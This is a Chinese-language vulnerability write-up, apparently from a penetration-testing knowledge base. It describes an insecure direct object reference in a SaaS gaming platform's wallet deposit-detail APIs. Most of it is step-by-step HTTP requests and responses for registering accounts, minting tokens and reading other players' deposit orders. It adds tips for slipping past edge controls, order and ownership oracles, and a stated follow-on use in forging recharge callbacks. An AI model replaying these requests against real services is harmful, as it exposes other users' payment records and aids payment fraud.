# saas-player 钱包族充值订单详情跨账号读取（payModeId=10/11，playerId 判据假阴性）

## 一句话
`/api/saas-player/{pc,h5}/wallet/{aliPayDetail,wechatPayDetail,bankTransfer}` 只校验 `Saas-Auth` 令牌有效性，**不比对订单归属**。任意自建玩家令牌 + 他人 19 位 `orderDepositId` → 200 返回他人充值订单的 orderId/金额/状态/渠道/创建时间。

**本条的核心增量**：virDeposit 钱包族（payModeId=10/11：1000 NOPAY、1002 EBPAY、1022 OsCQuickpass、1027 BOBIPAY）分支的**读侧 DTO 不回填 `id`/`playerId`/`tenantPlatId`**，所以「返回体 playerId ≠ 令牌持有者 → IDOR 成立」这一经典判据在该族**必然假阴性**（会误判为"没有 playerId 字段/读不到归属"）。必须改用后文的替代判据。

## 与同族既有条目的关系（不是重复）
- 同族条目 kb#706 已证 h5 三接口不比对订单 playerId（针对 `os_alipay` 等普通充值单，响应会回填 playerId，high）。
- 本条新增两点，此前未覆盖：
  1. 同一 IDOR 覆盖到 **virDeposit 钱包族 payModeId=10/11** 的订单（实测 1022 channel_OsCQuickpass 100 元单、1000 NOPAY 10 元单）。
  2. 钱包族读侧 DTO **脱钩**：`id/playerId/tenantPlatId` 恒空串，且 `url` 恒空 → 必须换判据，且该族不泄露 PII/支付链接，故定级 medium（低于 kb#706 的 high）。
- 因此本条可作为 kb#706 的**判据补丁**：打钱包族时直接套用 kb#706 的 playerId 判据会得到假阴性。

## 前置条件
1. 两枚可零成本自建的普通玩家账号（均无需实名/手机/充值）：
   - A：订单归属人，需先在 1000/1002/1022/1027 任一钱包通道下一单，拿到返回的 19 位 `orderDepositId`。
   - B：验证者，只需一个 access_token。
2. 注册（regType=1 明文）：
```http
POST /api/saas-pro-client-account-openapi/cash/h5/reg/player
Content-Type: application/json;charset=UTF-8

{"username":"<u>","password":"<md5(\"W$!\"+pwd+\"*&g@5\")>","regType":"1","advicePage":"0","deviceKey":"<uuid>"}
```
→ 200 / 196B `{"code":200,...}`，返回一次性 pin。

3. 换令牌：
```http
POST /api/saas-auth/oauth/token
Authorization: Basic <base64("h5:<secret>")>   # 从主站 H5 混淆 JS 的 $p() 取，勿写死
Identity-Type: player
Content-Type: application/x-www-form-urlencoded

grant_type=pin_code&code=<pin>&scope=all&deviceKey=<uuid>
```
→ 200 / ~1727B，`access_token` 中 `claims.player_id` 即 pid。

4. 请求头族（缺一不可）：
   - `Host` / `Origin-Domain`: `<主站域名>`（缺省回 59B「非法请求」）
   - `Identity-Type: player`
   - `Saas-Auth: bearer <token>`（小写 bearer + 空格）
   - `Authorization: bearer <token>`（部分部署双头都要）
   - `Content-Type: application/json;charset=UTF-8`
5. 直连源站（`requests` 用 `Session.trust_env=False`，`curl --noproxy '*'`）；边缘强制 TLS1.2，TLS1.3 会被间歇掐断。
6. 请求间隔 ≥12s（该族边缘对高频敏感），串行。

## 复现步骤（四步判据，缺一不可）

### ① 主证据：B 令牌读 A 的钱包族 1022 单（channel_OsCQuickpass）
```http
POST /api/saas-player/pc/wallet/aliPayDetail HTTP/1.1
Host: <HOST>
Origin-Domain: <HOST>
Identity-Type: player
Saas-Auth: bearer <B_TOKEN>
Authorization: bearer <B_TOKEN>
Content-Type: application/json;charset=UTF-8

{"id":"2119998172301529088"}
```
→ 200 / 524B / code=200：
```json
{"code":200,"success":true,"data":{"id":"","createTime":"2026-11-10 11:38:46","tenantPlatId":"","playerId":"","accountNo":"","amount":100.0000,"actualAmount":100.0000,"status":1,"payTypeGroupName":"支付宝","orderId":"2119998172301529088","payTypeCode":"channel_OsCQuickpass"},"msg":"操作成功"}
```
**注意 `id/playerId/tenantPlatId` 全是空串 —— 这是 DTO 脱钩，不是"读不到"。**

同单换 `h5/wallet/aliPayDetail` → 200/524B 逐字节同构；`h5/wallet/wechatPayDetail` → 200/524B 同构；`h5/wallet/bankTransfer` → 200/570B（可读 orderId/amount/status，`payModeId="11"`）。

### ② 钱包族第二通道复现：1000 NOPAY 单（纯 payModeId=10）
```http
POST /api/saas-player/pc/wallet/aliPayDetail
（同头）

{"id":"2119998337037017088"}
```
→ 200 / 497B / code=200：
```json
{"id":"","tenantPlatId":"","playerId":"","amount":10.0000,"actualAmount":10.0000,"status":3,"payTypeGroupName":"钱包","orderId":"2119998337037017088","payTypeCode":"NOPAY","payTypeName":"no钱包","createTime":"2026-11-10 11:39:25"}
```
证明覆盖整个钱包族，而非单一通道。

### ③ 决定性对照：同一 B 令牌读 A 的**非钱包族**单，吐出他人 playerId
```http
POST /api/saas-player/h5/wallet/aliPayDetail
（同头，仍为 B_TOKEN）

{"id":"2119998003757621248"}
```
→ 200 / 609B / code=200：
```json
{"id":"2119998003757621248","tenantPlatId":80,"playerId":28924959,"amount":200.0000,"actualAmount":200.0000,"status":1,"payTypeCode":"os_alipay","url":"https://pay.<第三方域名>/pay/SJ2119998009394728960"}
```
`playerId=28924959` = A，而请求者是 B（pid=29006861）。
**作用**：排除「B 账号/令牌/序列化故障」「该接口从不回填归属」，证明服务端确实不比对订单归属。

### ④ 阴性对照：ghost 单
```http
POST /api/saas-player/pc/wallet/aliPayDetail
{"id":"9999999999999999999"}
```
→ 200 / 83B `{"code":500,"success":false,"data":{},"msg":"您输入有误，请重新输入。"}`
**作用**：服务端有存在性判断，排除「全局无脑放行」。同时该回显可当订单存在性 oracle。

### ⑤ 写入侧归属阳性判据（推翻「钱包族没落归属键」）
```http
POST /api/saas-player/h5/wallet/getTransactionForThree
（A 的令牌）

{"type":1}
```
→ 200 / 133B：
```json
{"code":200,"success":true,"data":{"type":1,"orderId":"2119998670836502528","createTime":"2026-11-10 11:40:45"},"msg":"操作成功"}
```
`orderId` 恰为 A 的钱包族 1027 BOBIPAY 单。
同一请求换 **B 令牌** → 200 / 64B `{"code":200,"success":true,"data":{},"msg":"暂无承载数据"}`（B 无订单）。
**结论**：该读口按令牌 playerId 查本人最新充值单，能精确命中钱包族订单 → 写入侧归属键真实落库；`aliPayDetail` 里的 id/playerId 全空属**读侧 DTO 脱钩**。
副作用：`getTransactionForThree {"type":1}` 可作任意账号"是否有充值单 + 最新充值单号"的归属 oracle（`type=2` 非充值维度，恒空）。

## 判据汇总（钱包族专用）
| 步骤 | 现象 | 结论 |
|---|---|---|
| ①/② B 读 A 的钱包族单 | 200 code=200，orderId/amount/status/payTypeCode 全可读，**id/playerId/tenantPlatId 全空** | IDOR 疑似成立（**不能因 playerId 空就判阴性**） |
| ③ 同一 B 令牌读 A 的 1024 非钱包单 | 200 code=200，`playerId` = A ≠ B | 确认服务端不比对归属，IDOR 成立 |
| ④ ghost 单 | 200 code=500「您输入有误，请重新输入。」 | 有存在性判断，非全局零校验 |
| ⑤ A 令牌 getTransactionForThree type=1 | 200 且 orderId 精确命中钱包族单；B 令牌为空 | 写入侧归属存在，读侧 DTO 脱钩 |

**业务语义一律看 body 里的 `code`，HTTP 状态码恒 200，不要用 HTTP 码判定。**

## 失败时的常见原因
- **返回 `playerId:""` 就判"无此功能"** → 这是钱包族 DTO 脱钩，本条的核心陷阱；必须走 ③ + ⑤ 组合判据。
- 59B「非法请求」→ 缺 `Origin-Domain`。
- 10001「缺失令牌,鉴权失败」→ `Saas-Auth` 未带 / 用了大写 `Bearer` / 漏 `bearer ` 前缀。
- TLS `UNEXPECTED_EOF_WHILE_READING` → TLS1.3 被边缘掐断，强制 TLS1.2 并重试。
- 他人单也回 500「您输入有误」→ 该部署确实做了归属校验，本条不成立（换 pc/h5 多个 handler 复核再下结论）。
- 404 `No handler found` → 前缀写错；正确是 `/api/saas-player/{pc,h5}/wallet/...`。
- 订单属于其他 tenant → 可能走不同分支；先用同租户自建账号造单做基线。

## 影响（如实）
- 任意免费注册玩家可用自建令牌按 19 位雪花 `orderDepositId` 读取他人钱包族充值订单的**渠道、金额、实付、状态、创建时间**，并可通过 500/200 区分订单存在与否（订单状态侧信道）。
- 该族不泄露 PII、不泄露支付 URL（`url` 恒空），故 medium；其价值在于补齐 kb#706 的覆盖盲区，并为"充值回调伪造/上分"提供他人真实钱包单号与状态对照素材。

## 边界（不夸大）
- 仅验证读面。写面（`voucher/confirm` 等）在钱包族上的可达性**未验证**。
- 1002/1027 两单未单独跨账号读（16 请求额度用尽）；其 pc/h5 detail 在自读中与 1022/1000 逐字节同型，属同构推断。
- 未做批量枚举/规模化，A/B 均为本任务自建标记账号，未触碰真实玩家订单。

## 证伪条件
若 B 令牌读 A 的钱包族单返回与 ghost 单同构的 500「您输入有误」，或 403/权限拒绝，则归属校验存在，本条不成立。
若 ③ 中同一 B 令牌读 A 的 1024 单也返回空 playerId，则无法区分"无归属比对"与"整接口不落归属"，需再找归属 oracle 才能定论。